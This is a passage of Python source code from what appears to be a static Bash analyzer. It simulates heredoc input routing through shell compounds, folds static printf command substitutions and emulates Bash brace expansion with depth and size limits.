        actions.append((script_fd, None, _exec_replaces_shell(builtin, dirs)))
    elif builtin[:1] == ["read"]:
        consumed = _read_input(builtin[1:], dirs)
        if consumed is None:
            status = False
        else:
            fd, read = consumed
            route = redirects.routes.get(fd, fd)
            invalid_subscript = read.invalid_subscript and route is not None
            status = (
                _read_status(read, route, plan.bodies)
                if read.assigns and not invalid_subscript
                else False
            )
            actions.append((fd, read, False))
    else:
        actions.extend(
            (fd, _HeredocRead(None), False) for fd in _stdin_consumers(words)
        )
    _absorb_words(raw, dirs.assignments, literals)
    actions = _absorb_heredoc(plan, actions, redirects.routes, keep=True)
    _keep_input_routes(dirs, builtin, redirects, function=False)
    if status is not None:
        return index, status, actions, invalid_subscript
    ok, terminates = _heredoc_effect(words, previous, launch, redirects.routes, plan)
    return index, ok, actions, terminates


def _compound_ahead(tokens: list[str], index: int, marker: str) -> bool:
    return marker in tokens[index:]


def _heredoc_group(
    tokens: list[str],
    index: int,
    literals: dict[str, str],
    plan: _HeredocPlan,
    counter: list[int],
    closer: str,
    dirs: "_Dirs",
    *,
    keep: bool,
    func_name: str | None = None,
) -> tuple[int, bool, list[_HeredocAction]]:
    """A subshell or brace group. Redirects after the closer apply to its body."""
    group_dirs = dirs if closer == "}" and func_name is None else _copy_dirs(dirs)
    inherited = dict(group_dirs.input_fds)
    redirects: _InputRedirects | None = None
    tested = False
    if keep and func_name is None:
        # Number body redirects first, then install the group's redirects
        # before evaluating any of the commands that inherit them.
        suffix_counter = list(counter)
        end, _, _ = _heredoc_commands(
            tokens,
            index + 1,
            literals,
            plan,
            suffix_counter,
            closer,
            group_dirs,
            keep=False,
        )
        if end < len(tokens) and tokens[end] == closer:
            after, redirects = _heredoc_redirect_suffix(
                tokens,
                end + 1,
                literals,
                suffix_counter,
                inherited,
                known=group_dirs.assignments,
            )
            tested = tokens[after : after + 1] in (["&&"], ["||"])
            if not redirects.failed:
                group_dirs.input_fds = redirects.routes
            else:
                keep = False
    index, ok, actions = _heredoc_commands(
        tokens,
        index + 1,
        literals,
        plan,
        counter,
        closer,
        group_dirs,
        keep=keep,
        tested=tested,
    )
    if index < len(tokens) and tokens[index] == closer:
        index += 1
    index, suffix = _heredoc_redirect_suffix(tokens, index, literals, counter)
    if func_name is not None:
        actions = _absorb_heredoc(
            plan,
            actions,
            suffix.routes,
            keep=keep and not suffix.failed,
            func_name=func_name,
        )
    if redirects is not None:
        _restore_group_routes(group_dirs, inherited, redirects)
        if redirects.failed:
            return index, False, []
    return index, ok, actions


def _heredoc_keyword(
    tokens: list[str],
    index: int,
    literals: dict[str, str],
    plan: _HeredocPlan,
    counter: list[int],
    dirs: "_Dirs",
    *,
    keep: bool,
) -> tuple[int, bool, list[_HeredocAction]] | None:
    """Walk ``if`` / ``while`` / ``until`` / ``for`` / ``case`` / a function.

    Return None when the keyword is not that compound, so the caller can treat
    it as an ordinary word.
    """
    token = tokens[index]
    braces = {"{": "{", "}": "}"}
    actions: list[_HeredocAction]
    header = _function_header(tokens, index, braces, literals)
    if header is not None:
        name_token, opener = header
        name = _restore_command_word(name_token, literals)
        if (
            keep
            and (
                definition := _parse_function_piece(
                    tokens, index, 0, braces, literals, "}"
                )
            )
            is not None
        ):
            dirs.functions[name] = (definition[0], literals)
        index, _ok, actions = _heredoc_group(
            tokens,
            opener,
            literals,
            plan,
            counter,
            "}",
            dirs,
            keep=keep,
            func_name=name,
        )
        return index, True, actions
    parser = _COMPOUND_PARSERS.get(token)
    if parser is None:
        return None
    inherited = dirs.input_fds
    redirects = None
    if keep and (compound := parser(tokens, index, 0, braces, literals, ")")):
        piece, after = compound
        if piece.redirects:
            suffix = after - len(piece.redirects)
            first = counter[0] + sum(
                _restore_shell_word(word, literals) == "<<"
                for word in tokens[index:suffix]
            )
            _, redirects = _heredoc_redirect_suffix(
                tokens, suffix, literals, [first], inherited, known=dirs.assignments
            )
            if not redirects.failed:
                dirs.input_fds = redirects.routes
    result = _heredoc_keyword_body(
        tokens,
        index,
        literals,
        plan,
        counter,
        dirs,
        keep=keep and (redirects is None or not redirects.failed),
    )
    if result is None:
        return None
    index, ok, actions = result
    index, suffix_routes = _heredoc_redirect_suffix(tokens, index, literals, counter)
    if redirects is None:
        actions = _absorb_heredoc(plan, actions, suffix_routes.routes, keep=keep)
    else:
        _restore_group_routes(dirs, inherited, redirects)
        if redirects.failed:
            return index, False, []
    return index, ok, actions


def _heredoc_keyword_body(
    tokens: list[str],
    index: int,
    literals: dict[str, str],
    plan: _HeredocPlan,
    counter: list[int],
    dirs: "_Dirs",
    *,
    keep: bool,
) -> tuple[int, bool, list[_HeredocAction]] | None:
    token = tokens[index]
    if token == "if" and _compound_ahead(tokens, index, "then"):
        index += 1
        actions = []
        ran = False
        ok = True
        while index < len(tokens):
            index, cond_ok, cond_actions = _heredoc_commands(
                tokens,
                index,
                literals,
                plan,
                counter,
                None,
                dirs,
                keep=keep,
                tested=True,
                terminators=frozenset({"then", "fi"}),
            )
            if index >= len(tokens) or tokens[index] != "then":
                break
            index += 1
            take = keep and cond_ok and not ran
            index, body_ok, body_actions = _heredoc_commands(
                tokens,
                index,
                literals,
                plan,
                counter,
                None,
                dirs,
                keep=take,
                terminators=frozenset({"elif", "else", "fi"}),
            )
            if not ran:
                actions.extend(cond_actions)
            if cond_ok and not ran:
                actions.extend(body_actions)
                ok = body_ok
                ran = True
            if index < len(tokens) and tokens[index] == "elif":
                index += 1
                continue
            break
        if index < len(tokens) and tokens[index] == "else":
            index += 1
            index, else_ok, else_actions = _heredoc_commands(
                tokens,
                index,
                literals,
                plan,
                counter,
                None,
                dirs,
                keep=keep and not ran,
                terminators=frozenset({"fi"}),
            )
            if not ran:
                actions.extend(else_actions)
                ok = else_ok
                ran = True
        if index < len(tokens) and tokens[index] == "fi":
            index += 1
        if not ran:
            ok = True
        return index, ok, actions
    if token in {"while", "until"} and _compound_ahead(tokens, index, "do"):
        kind = token
        index += 1
        index, cond_ok, cond_actions = _heredoc_commands(
            tokens,
            index,
            literals,
            plan,
            counter,
            None,
            dirs,
            keep=keep,
            tested=True,
            terminators=frozenset({"do", "done"}),
        )
        if index < len(tokens) and tokens[index] == "do":
            index += 1
        take = cond_ok if kind == "while" else not cond_ok
        index, body_ok, body_actions = _heredoc_commands(
            tokens,
            index,
            literals,
            plan,
            counter,
            None,
            dirs,
            keep=keep and take,
            terminators=frozenset({"done"}),
        )
        if index < len(tokens) and tokens[index] == "done":
            index += 1
        actions = list(cond_actions)
        ok = True
        if take:
            actions.extend(body_actions)
            ok = body_ok
        return index, ok, actions
    if token in {"for", "select"} and _compound_ahead(tokens, index, "do"):
        index += 2
        words: list[str] = []
        saw_in = False
        if index < len(tokens) and tokens[index] == "in":
            saw_in = True
            index += 1
            while index < len(tokens) and tokens[index] not in _LIST_END | {
                "do",
                "done",
            }:
                words.append(tokens[index])
                index += 1
            if index < len(tokens) and tokens[index] in {";", "\n"}:
                index += 1
        if index < len(tokens) and tokens[index] == "do":
            index += 1
        take = bool(words) or not saw_in
        # ``for name; do`` iterates ``$@``. With no parameters the body is skipped.
        if not saw_in:
            take = False
        index, body_ok, body_actions = _heredoc_commands(
            tokens,
            index,
            literals,
            plan,
            counter,
            None,
            dirs,
            keep=keep and take and bool(words),
            terminators=frozenset({"done"}),
        )
        if index < len(tokens) and tokens[index] == "done":
            index += 1
        actions = body_actions if words else []
        return index, True if not words else body_ok, actions
    if token == "case" and _compound_ahead(tokens, index, "esac"):
        subject = (
            _restore_command_word(tokens[index + 1], literals)
            if index + 1 < len(tokens)
            else ""
        )
        index += 2
        if index < len(tokens) and tokens[index] == "in":
            index += 1
        actions = []
        ok = True
        matched = False
        while index < len(tokens) and tokens[index] != "esac":
            if tokens[index] in {"\n", ";"}:
                index += 1
                continue
            patterns: list[str] = []
            while index < len(tokens) and tokens[index] not in {")", "esac"}:
                if tokens[index] != "|":
                    patterns.append(_restore_command_word(tokens[index], literals))
                index += 1
            if index < len(tokens) and tokens[index] == ")":
                index += 1
            hit = (not matched) and any(
                _case_match(subject, pattern) for pattern in patterns
            )
            index, arm_ok, arm_actions = _heredoc_commands(
                tokens,
                index,
                literals,
                plan,
                counter,
                None,
                dirs,
                keep=keep and hit,
                terminators=frozenset({";;", ";&", ";;&", "esac"}),
            )
            if index < len(tokens) and tokens[index] in {";;", ";&", ";;&"}:
                index += 1
            if hit:
                actions = arm_actions
                ok = arm_ok
                matched = True
        if index < len(tokens) and tokens[index] == "esac":
            index += 1
        if not matched:
            ok = True
        return index, ok, actions
    return None


def _heredoc_commands(
    tokens: list[str],
    index: int,
    literals: dict[str, str],
    plan: _HeredocPlan,
    counter: list[int],
    closing: str | None,
    dirs: "_Dirs",
    *,
    keep: bool,
    tested: bool = False,
    terminators: frozenset[str] = frozenset(),
) -> tuple[int, bool, list[_HeredocAction]]:
    """Walk one list. Return the next index, status, and parent-descriptor reads."""
    prev_op = ";"
    prev_ok = True
    stopped = False
    piped_in = False
    negated = False
    all_ok = True
    collected: list[_HeredocAction] = []
    while index < len(tokens):
        token = tokens[index]
        if token == closing or token in terminators:
            break
        if token in _LIST_END:
            prev_op = token if token in {"&&", "||"} else ";"
            index += 1
            continue
        if token in _PIPES:
            index += 1
            continue
        executes = (
            keep
            and not stopped
            and not dirs.noexec
            and dirs.exit_status is None
            and (prev_op != "&&" or prev_ok)
            and (prev_op != "||" or not prev_ok)
        )
        started = index
        if not piped_in:
            index, negated = _pipeline_prefix(tokens, index, literals)
            all_ok = True
        if index == len(tokens):
            break
        if tokens[index] == "coproc":
            index += 1
        if index == len(tokens):
            break
        token = tokens[index]
        stage_dirs = _copy_dirs(dirs)
        stage_dirs.ignore_errexit |= negated or tested
        if piped_in:
            stage_dirs.input_fds["0"] = _InputSource(None)
        actions: list[_HeredocAction] = []
        terminates = False
        if isinstance(arithmetic := literals.get(token), _ArithmeticExpression):
            index, _descriptors = _heredoc_redirect_suffix(
                tokens, index + 1, literals, counter
            )
            ok = _arithmetic_succeeds([arithmetic], stage_dirs) if executes else True
        elif token in {"(", "{"}:
            index, ok, actions = _heredoc_group(
                tokens,
                index,
                literals,
                plan,
                counter,
                ")" if token == "(" else "}",
                stage_dirs,
                keep=executes,
            )
        else:
            parsed = _heredoc_keyword(
                tokens, index, literals, plan, counter, stage_dirs, keep=executes
            )
            if parsed is None:
                index, ok, actions, terminates = _heredoc_simple(
                    tokens,
                    index,
                    literals,
                    plan,
                    counter,
                    closing,
                    terminators,
                    prev_ok,
                    stage_dirs,
                    keep=executes,
                )
            else:
                index, ok, actions = parsed
        piped_out = index < len(tokens) and tokens[index] in _PIPES
        if executes:
            # Only the first stage inherits standard input from the enclosing list.
            collected.extend(
                action for action in actions if not piped_in or action[0] != "0"
            )
            all_ok &= ok
            if not piped_out:
                prev_ok = _pipeline_status(ok, all_ok, dirs.pipefail, negated)
                term = tokens[index] if index < len(tokens) else ";"
                lastpipe = (
                    piped_in
                    and "lastpipe" in dirs.shopt_options
                    and not dirs.monitor
                    and term != "&"
                )
                if not piped_in or lastpipe:
                    dirs.assignments = stage_dirs.assignments
                    dirs.associative_arrays = stage_dirs.associative_arrays
                    dirs.functions = stage_dirs.functions
                    dirs.pipefail = stage_dirs.pipefail
                    dirs.errexit = stage_dirs.errexit
                    dirs.monitor = stage_dirs.monitor
                    dirs.shopt_options = stage_dirs.shopt_options
                    dirs.set_options = stage_dirs.set_options
                    if term != "&":
                        dirs.variables = stage_dirs.variables
                        dirs.local_variables = stage_dirs.local_variables
                        if lastpipe:
                            _restore_pipeline_stdin(
                                stage_dirs, dirs.input_fds.get("0", "0")
                            )
                        dirs.input_fds = stage_dirs.input_fds
                        dirs.noexec = stage_dirs.noexec
                        stopped = terminates or stage_dirs.exit_status is not None
                        if stage_dirs.abort_shell:
                            dirs.abort_shell = True
                            dirs.exit_status = False
                if (
                    not prev_ok
                    and dirs.errexit
                    and not (dirs.ignore_errexit or tested)
                    and not negated
                    and term not in {"&&", "||", "&"}
                ):
                    stopped = True
        piped_in = piped_out
        if index == started:
            index += 1
    return index, prev_ok, collected


def _shell_heredoc_plan(
    header: str,
    bodies: list[str | None],
    prior_heredocs: int,
    dirs: "_Dirs",
    depth: int,
) -> tuple[_HeredocPlan, bool]:
    """Find input scripts and whether the list continues after this line."""
    tokens, literals = _execution_tokens(
        header, group_braces=True, capture_substitutions=True
    )
    braces = {
        token: brace
        for token, brace in literals.items()
        if token.endswith(("brace{\0", "brace}\0"))
    }
    tokens = [braces.get(token, token) for token in _separate_control_tokens(tokens)]
    plan = _HeredocPlan(
        bodies={
            i - prior_heredocs: _InputSource(body)
            for i, body in enumerate(bodies)
            if body is not None
        },
        depth=depth,
    )
    # A continued header can include redirects whose bodies were already read.
    counter = [-prior_heredocs]
    continued = bool(tokens and tokens[-1] in _PIPES | {"&&", "||"})
    planning_dirs = _copy_dirs(dirs) if continued else dirs
    _heredoc_commands(
        tokens, 0, literals, plan, counter, None, planning_dirs, keep=True
    )
    return plan, continued


def _fold_printf_substitution(
    body: str, *, allow_absolute: bool
) -> tuple[str, str] | None:
    """Return printf's stdout and any fd-0 redirects the fold must keep."""
    prefixes: tuple[str, ...] = (
        "printf",
        "command",
        "'command",
        '"command',
        "builtin",
        "'builtin",
        '"builtin',
    )
    if allow_absolute:
        prefixes = (
            *prefixes,
            "/",
            "'/",
            '"/',
            "export",
            "'export",
            '"export',
        )
    head = body.lstrip()
    candidate = head.startswith(prefixes)
    if not candidate and allow_absolute:
        try:
            words = shlex.split(body, posix=True)
        except ValueError:
            words = []
        assignments = 0
        while assignments < len(words) and _ASSIGN_PREFIX.match(words[assignments]):
            assignments += 1
        candidate = assignments > 0 and words[assignments : assignments + 1] in (
            ["command"],
            ["builtin"],
        )
    # ``</dev/null printf`` and ``0</dev/null printf`` still run printf.
    if not candidate and (
        head[:1] in "<>" or re.match(r"[0-9]+(?:<<<|<<|<>|<&|<|>>|>\||>&|>)", head)
    ):
        candidate = True
    if not candidate:
        return None
    folded = _static_printf_parts(body, allow_command=allow_absolute)
    if folded is None:
        return None
    output, suffix = folded
    # Command substitution drops NUL bytes from the output.
    return output.replace("\0", ""), suffix


def _substitution_word_continues(value: str, end: int) -> bool:
    """True when text glued to ``$(...)`` is part of the same word."""
    if end >= len(value):
        return False
    return value[end] not in " \t\r\n;|&()<>"


def _double_quoted_suffix_fits(value: str, index: int) -> bool:
    """True when a redirect can sit just outside the closing double quote.

    ``index`` is the first character after the substitution, still inside
    the quotes. Gluing more text after the closing quote (``"$(...)"extra``)
    would be split by a redirect, so the substitution is left in place.
    """
    length = len(value)
    while index < length:
        char = value[index]
        if char == "\\" and index + 1 < length:
            index += 2
            continue
        if char == '"':
            nxt = index + 1
            return nxt >= length or value[nxt] in " \t\r\n;|&()<>"
        if value.startswith(("$(", "<(", ">("), index):
            end = _balanced_paren(value, index + 1)
            if end is None:
                return False
            index = end
            continue
        if char == "`":
            nxt = value.find("`", index + 1)
            if nxt < 0:
                return False
            index = nxt + 1
            continue
        index += 1
    return False


def _unescape_backtick(body: str) -> str:
    """Undo the backslash escapes bash removes inside backticks."""
    return re.sub(r"\\([\\`$])", r"\1", body)


def _escape_backtick(body: str) -> str:
    """Put back the backslashes ``_unescape_backtick`` removes.

    Brace expansion has to see the unescaped body, including a nested
    backtick. The outer span is still delimited by an unescaped backtick, so
    the expanded body is escaped again and execution undoes that once.
    """
    return re.sub(r"([\\`$])", r"\\\1", body)


def _splice_printf(
    parts: list[str],
    pending: str,
    value: str,
    end: int,
    output: str,
    suffix: str,
    *,
    double: bool,
    folded_statuses: dict[str, str] | None,
    conditions: list[tuple[int, tuple[str, str, str]]],
) -> tuple[bool, str]:
    """Append folded printf text. False leaves the substitution in place."""
    attach = True
    if suffix:
        if double:
            attach = _double_quoted_suffix_fits(value, end)
        elif _substitution_word_continues(value, end):
            attach = False
    if not attach:
        return False, pending
    if folded_statuses is not None:
        marker = f"\0literal_folded{len(folded_statuses)}\0"
        while marker in value:
            marker = marker[:-1] + "_\0"
        folded_statuses[marker] = _FoldedSubstitution(
            tuple(condition for _, condition in conditions)
        )
        parts.append(marker)
    parts.append(_quote_expansion(output, double))
    if suffix and double:
        pending += suffix
    elif suffix:
        parts.append(suffix)
    return True, pending


def _expand_printf_subs(
    value: str,
    *,
    allow_absolute: bool = False,
    folded_statuses: dict[str, str] | None = None,
) -> str:
    """Replace a static ``$(printf ...)`` with the text printf would write."""
    parts: list[str] = []
    index = 0
    length = len(value)
    single = False
    double = False
    pending = ""
    conditions: list[tuple[int, tuple[str, str, str]]] = []
    while index < length:
        char = value[index]
        if single:
            parts.append(char)
            if char == "'":
                single = False
            index += 1
            continue
        if char == "\\" and not double:
            parts.append(value[index : index + 2])
            index += 2
            continue
        if char == "'" and not double:
            single = True
            parts.append(char)
            index += 1
            continue
        if char == '"':
            closing = double
            double = not double
            parts.append(char)
            if closing and pending:
                parts.append(pending)
                pending = ""
            index += 1
            continue
        while conditions and index >= conditions[-1][0]:
            conditions.pop()
        if (
            char == "$"
            and folded_statuses is not None
            and (parameter := _CONDITIONAL_PARAMETER.match(value, index))
            and (end := _parameter_end(value, parameter.end(), '"' if double else ""))
            is not None
        ):
            conditions.append((end, (parameter[1], parameter[2], parameter[3])))
        if value.startswith("$(", index):
            end = _balanced_paren(value, index + 1)
            if end is not None:
                # The body is its own shell context, so nested quotes must not
                # toggle the quotes that surround this substitution.
                original_body = value[index + 2 : end - 1]
                body = _expand_printf_subs(original_body, allow_absolute=allow_absolute)
                folded = _fold_printf_substitution(body, allow_absolute=allow_absolute)
                if folded is not None:
                    output, suffix = folded
                    spliced, pending = _splice_printf(
                        parts,
                        pending,
                        value,
                        end,
                        output,
                        suffix,
                        double=double,
                        folded_statuses=folded_statuses,
                        conditions=conditions,
                    )
                    if spliced:
                        index = end
                        continue
                kept_body = body if folded_statuses is None else original_body
                parts.append(f"$({kept_body})")
                index = end
                continue
        if char == "`" and (backticks := _BACKTICK_BODY.match(value, index)):
            # A non-printf backtick stays byte-for-byte. Only a static printf
            # is replaced, the same way ``$(printf ...)`` is.
            original = value[index : backticks.end()]
            inner = _expand_printf_subs(
                _unescape_backtick(backticks.group(1)),
                allow_absolute=allow_absolute,
            )
            folded = _fold_printf_substitution(inner, allow_absolute=allow_absolute)
            if folded is not None:
                output, suffix = folded
                spliced, pending = _splice_printf(
                    parts,
                    pending,
                    value,
                    backticks.end(),
                    output,
                    suffix,
                    double=double,
                    folded_statuses=folded_statuses,
                    conditions=conditions,
                )
                if not spliced:
                    parts.append(original)
            else:
                parts.append(original)
            index = backticks.end()
            continue
        parts.append(char)
        index += 1
    return "".join(parts)


def _quote_expansion(value: str, double_quoted: bool) -> str:
    if double_quoted:
        return re.sub(r'([\\$"`])', r"\\\1", value)
    # A digit produced by expansion is a word even when it precedes a redirect.
    if value.isascii() and value.isdecimal():
        return f"'{value}'"
    return shlex.quote(value)


_GLOB_CLASS = re.compile(r"\[([A-Za-z0-9]+)\]")
_REGEX_INTERVAL = re.compile(r"\{(?:[0-9]+,[0-9]*|,[0-9]+)\}")
# Nested ``$(...)`` / backticks re-enter brace expansion. Past this depth the
# span stays intact; executing the body expands it from depth zero. The same
# bound limits how deeply brace lists nest inside each other.
_BRACE_SPAN_DEPTH = 32
# A word expands to at most this many alternatives; a larger list stays whole.
_BRACE_WORD_LIMIT = 32
_LEXED_PLACEHOLDER = re.compile(r"\0literal[^\0]*\0")


def _command_span_end(value: str, index: int) -> int | None:
    """Index just past an unquoted substitution span.

    ``$(...)``, backticks, and process substitutions are one word fragment.
    ``<(`` and ``>(`` have to be recognized here because the brace pass
    otherwise splits on ``<``, ``>``, and ``(``.
    """
    if value.startswith(("$(", "<(", ">("), index) and not value.startswith(
        "$((", index
    ):
        return _balanced_paren(value, index + 1)
    if value.startswith("`", index) and (match := _BACKTICK_BODY.match(value, index)):
        return match.end()
    return None


def _double_quoted_substitution_end(value: str, index: int) -> int | None:
    """End of a ``$(...)`` or backtick that sits inside double quotes.

    The span is a new quoting context. A nested quote must not flip the
    surrounding double quotes, and a single-quoted continuation in the body
    stays literal. Process substitutions are ordinary text inside double
    quotes. ``$((`` is arithmetic, not a command substitution.
    """
    command = value.startswith("$(", index) and not value.startswith("$((", index)
    if not command and not value.startswith("`", index):
        return None
    end = _command_span_end(value, index)
    if end is None or end <= index:
        return None
    return end


def _double_quoted_end(text: str, index: int) -> int:
    """Index just past the double-quoted string that opens at ``index``."""
    index += 1
    while index < len(text):
        char = text[index]
        if char == "\\":
            index += 2
            continue
        if char == '"':
            return index + 1
        if text.startswith("${", index):
            end = _parameter_end(text, index + 2, '"')
            if end is not None:
                index = end
                continue
        end = _double_quoted_substitution_end(text, index)
        index = end if end is not None else index + 1
    return len(text)


def _brace_skip(text: str, index: int, *, lexed: bool = False) -> int | None:
    """End of a span that brace expansion treats as one opaque piece.

    Bash's brace scanner passes over quoted text, escapes, ``${...}``,
    ``$(...)``, backticks, and arithmetic without looking inside them. A
    lexed word has no quotes or escapes left: shlex removed them and quoted
    punctuation is a placeholder, so only ``${...}`` remains to skip.
    """
    if text.startswith("${", index):
        return _parameter_end(text, index + 2, "")
    if lexed:
        return None
    char = text[index]
    if char == "\\":
        return min(index + 2, len(text))
    if char == "'":
        end = text.find("'", index + 1)
        return len(text) if end == -1 else end + 1
    if char == '"':
        return _double_quoted_end(text, index)
    if text.startswith("$((", index):
        return _arithmetic_end(text, index + 1)
    span_end = _command_span_end(text, index)
    return span_end if span_end is not None and span_end > index else None


def _brace_list(
    text: str, index: int, *, lexed: bool = False
) -> tuple[int, list[str]] | None:
    """End and raw alternatives of the brace list that opens at ``index``.

    Like Bash, the list closes at the matching ``}``, nested lists included,
    and needs a comma at its own level. Opaque spans (see ``_brace_skip``)
    cannot hold its comma or braces. An unquoted blank or shell metacharacter
    ends the word, so no list closes past it.
    """
    depth = 0
    commas: list[int] = []
    position = index
    while position < len(text):
        end = _brace_skip(text, position, lexed=lexed)
        if end is not None:
            position = end
            continue
        char = text[position]
        if not lexed and (char.isspace() or char in ";|&()<>"):
            return None
        if char == "{":
            depth += 1
            if depth > _BRACE_SPAN_DEPTH:
                return None
        elif char == "}":
            depth -= 1
            if not depth:
                if not commas:
                    return None
                bounds = [index, *commas, position]
                return position + 1, [
                    text[start + 1 : stop]
                    for start, stop in zip(bounds, bounds[1:], strict=False)
                ]
        elif char == "," and depth == 1:
            commas.append(position)
        position += 1
    return None


def _brace_words(fragment: str, depth: int = 0) -> list[str]:
    """Every word one brace-list alternative expands to, nested lists included."""
    if depth >= _BRACE_SPAN_DEPTH or "{" not in fragment:
        return [fragment]
    variants = [""]
    start = index = 0
    while index < len(fragment):
        end = _brace_skip(fragment, index)
        if end is not None:
            index = end
            continue
        found = (
            _brace_choices(fragment, index, depth) if fragment[index] == "{" else None
        )
        if found is None:
            index += 1
            continue
        end, choices = found
        if choices and len(variants) * len(choices) <= _BRACE_WORD_LIMIT:
            prefix = fragment[start:index]
            variants = [
                word + prefix + choice for word in variants for choice in choices
            ]
            start = end
        index = end
    return [word + fragment[start:] for word in variants]


def _brace_choices(
    text: str, index: int, depth: int = 0
) -> tuple[int, list[str]] | None:
    """End of the brace list at ``index`` and the words it expands to.

    The word list is empty when the list is too large to enumerate; the
    caller then keeps it as written.
    """
    found = _brace_list(text, index)
    if found is None:
        return None
    end, alternatives = found
    if len(alternatives) > _BRACE_WORD_LIMIT:
        return end, []
    choices = [
        word
        for alternative in alternatives
        for word in _brace_words(alternative, depth + 1)
    ]
    return end, choices if len(choices) <= _BRACE_WORD_LIMIT else []


def _lexed_brace_list(token: str) -> bool:
    """True when a lexed word still holds an unquoted brace list."""
    if "{" not in token:
        return False
    word = _LEXED_PLACEHOLDER.sub("\0", token)
    return any(
        _brace_list(word, index, lexed=True) is not None
        for index, char in enumerate(word)
        if char == "{" and (not index or word[index - 1] != "$")
    )


def _expanded_command_span(value: str, index: int, end: int, depth: int) -> str:
    """Expand braces inside a substitution without letting them leave it.

    Bash removes a backslash before ``$``, ``\\``, or a backtick before it
    parses a backtick body. Nested backticks and ``$name`` are real syntax
    only after that removal. The expanded body is escaped again so the outer
    span still ends at the same backtick; execution undoes the escape once.
    """
    if value.startswith("`", index):
        body = _unescape_backtick(value[index + 1 : end - 1])
        expanded = _expand_braces_and_classes(body, _depth=depth + 1)
        return "`" + _escape_backtick(expanded) + "`"
    body = _expand_braces_and_classes(value[index + 2 : end - 1], _depth=depth + 1)
    return value[index : index + 2] + body + value[end - 1]


def _join_unquoted_continuations(value: str, *, _depth: int = 0) -> str:
    """Drop a backslash-newline that brace expansion has to see through.

    Single quotes keep both characters. A ``$(...)`` or backtick inside
    double quotes is its own quoting context, so a nested quote does not
    change the surrounding doubles and a single-quoted continuation in that
    body is kept. A word-start ``#`` comment keeps a continuation too,
    because the comment consumed the backslash and the newline still ends
    the line. Other continuations are removed before a brace list is
    matched, which is earlier than the execution lexer joins them.
    """
    if "\\\n" not in value and "\\\r\n" not in value:
        return value
    parts: list[str] = []
    index = 0
    length = len(value)
    single = False
    double = False
    word_start = True
    while index < length:
        char = value[index]
        if single:
            parts.append(char)
            if char == "'":
                single = False
            index += 1
            continue
        if char == "\\" and index + 1 < length:
            if value.startswith("\\\r\n", index):
                index += 3
                continue
            nxt = value[index + 1]
            if nxt == "\n":
                index += 2
                continue
            parts.append(char + nxt)
            word_start = False
            index += 2
            continue
        if char == "#" and not double and word_start:
            end = value.find("\n", index)
            if end == -1:
                parts.append(value[index:])
                break
            parts.append(value[index : end + 1])
            index = end + 1
            word_start = True
            continue
        if (
            double
            and _depth < _BRACE_SPAN_DEPTH
            and (span_end := _double_quoted_substitution_end(value, index)) is not None
        ):
            opener = 1 if value.startswith("`", index) else 2
            parts.append(value[index : index + opener])
            parts.append(
                _join_unquoted_continuations(
                    value[index + opener : span_end - 1], _depth=_depth + 1
                )
            )
            parts.append(value[span_end - 1])
            index = span_end
            word_start = False
            continue
        if char == "'" and not double:
            single = True
            word_start = False
        elif char == '"':
            double = not double
            word_start = False
        else:
            word_start = char.isspace() or char in ";|&()<>"
        parts.append(char)
        index += 1
    return "".join(parts)


def _shell_keyword_at(text: str, index: int, word: str) -> bool:
    """True when ``word`` occupies a whole shell word starting at ``index``."""
    end = index + len(word)
    return text.startswith(word, index) and (
        end == len(text) or text[end] in _SHELL_WORD_BREAKS
    )


def _standalone_shell_brace(text: str, index: int) -> bool:
    """True when ``{`` or ``}`` is its own word, not part of a brace list."""
    return index + 1 == len(text) or text[index + 1] in _SHELL_WORD_BREAKS


@dataclass
class _CaseBraceFrame:
    """One open ``case`` while brace lists in its subject or patterns are kept."""

    state: str
    nest: int


class _CaseBraceScan:
    """Case subjects and patterns whose brace lists must stay one word.

    Expanding those lists retokenizes the compound: the subject becomes extra
    words, so the command is no longer a case, and a pattern list becomes
    several patterns that glob-match the expanded pieces. Words in an arm body
    still expand. ``nest`` counts groups and conditionals inside the open case
    so a ``;;`` or ``esac`` inside them does not close the outer arm.
    """

    def __init__(self) -> None:
        self.frames: list[_CaseBraceFrame] = []
        self.nest = 0

    @property
    def preserve(self) -> bool:
        return bool(self.frames) and self.frames[-1].state in {"subject", "pattern"}

    def feed(
        self,
        text: str,
        index: int,
        *,
        word_start: bool,
        command_start: bool,
        in_conditional: bool,
    ) -> None:
        char = text[index]
        if self.frames:
            frame = self.frames[-1]
            if frame.state == "case_word":
                # The remaining letters of the keyword are not the subject.
                if char in _SHELL_WORD_BREAKS:
                    frame.state = "need_subject"
                return
            if frame.state == "need_subject":
                if char not in " \t\r\n":
                    frame.state = "subject"
            elif frame.state == "subject":
                if char in _SHELL_WORD_BREAKS:
                    frame.state = "need_in"
            elif frame.state == "need_in":
                if word_start and _shell_keyword_at(text, index, "in"):
                    frame.state = "pattern"
                    return
            elif frame.state == "pattern":
                if char == ")":
                    frame.state = "body"
                    return
                if word_start and _shell_keyword_at(text, index, "esac"):
                    self.frames.pop()
                    return
            elif frame.state == "body":
                if self.nest == frame.nest and text.startswith(
                    (";;&", ";;", ";&"), index
                ):
                    frame.state = "pattern"
                    return
                if (
                    self.nest == frame.nest
                    and word_start
                    and command_start
                    and _shell_keyword_at(text, index, "esac")
                ):
                    self.frames.pop()
                    return
                if not in_conditional:
                    if char == "(":
                        self.nest += 1
                    elif char == ")" and self.nest:
                        self.nest -= 1
                    elif (
                        char in "{}"
                        and word_start
                        and _standalone_shell_brace(text, index)
                    ):
                        if char == "{":
                            self.nest += 1
                        elif self.nest:
                            self.nest -= 1
        if (
            not in_conditional
            and word_start
            and command_start
            and (not self.frames or self.frames[-1].state == "body")
            and _shell_keyword_at(text, index, "case")
        ):
            self.frames.append(_CaseBraceFrame("case_word", self.nest))


_ASSIGNMENT_START = re.compile(r"[A-Za-z_][A-Za-z0-9_]*(?:\[[^\]\s]*\])?\+?=")
# A ``[N]=`` element of a compound assignment such as ``x=([1]=rm)``.
_COMPOUND_KEY_START = re.compile(r"\[[^\]\s]*\]\+?=")


class _WordBraceScan:
    """Words whose brace lists Bash never expands into several words.

    An assignment before the command name keeps ``a=X{2,3}`` whole, and so
    does the word after a redirect operator. A here-string word and a heredoc
    delimiter are never brace-expanded. Any other target would expand to
    several words, which is an ambiguous redirect; the executor reports that
    failure for the list it finds there (see ``_restore_redirect_target``).
    Declaration builtins such as ``export a=X{2,3}`` take ordinary arguments,
    so their lists still expand.
    """

    def __init__(self) -> None:
        self.command_start = True
        self.redirect_pending = False
        self.role = ""
        self.subscript_end = 0
        self.function_name = False
        self.compound = False

    def escaped_word(self) -> None:
        """A word that opens with a backslash is never an assignment."""
        self.role = "redirect" if self.redirect_pending else ""
        if not self.redirect_pending:
            self.command_start = False
        self.redirect_pending = False

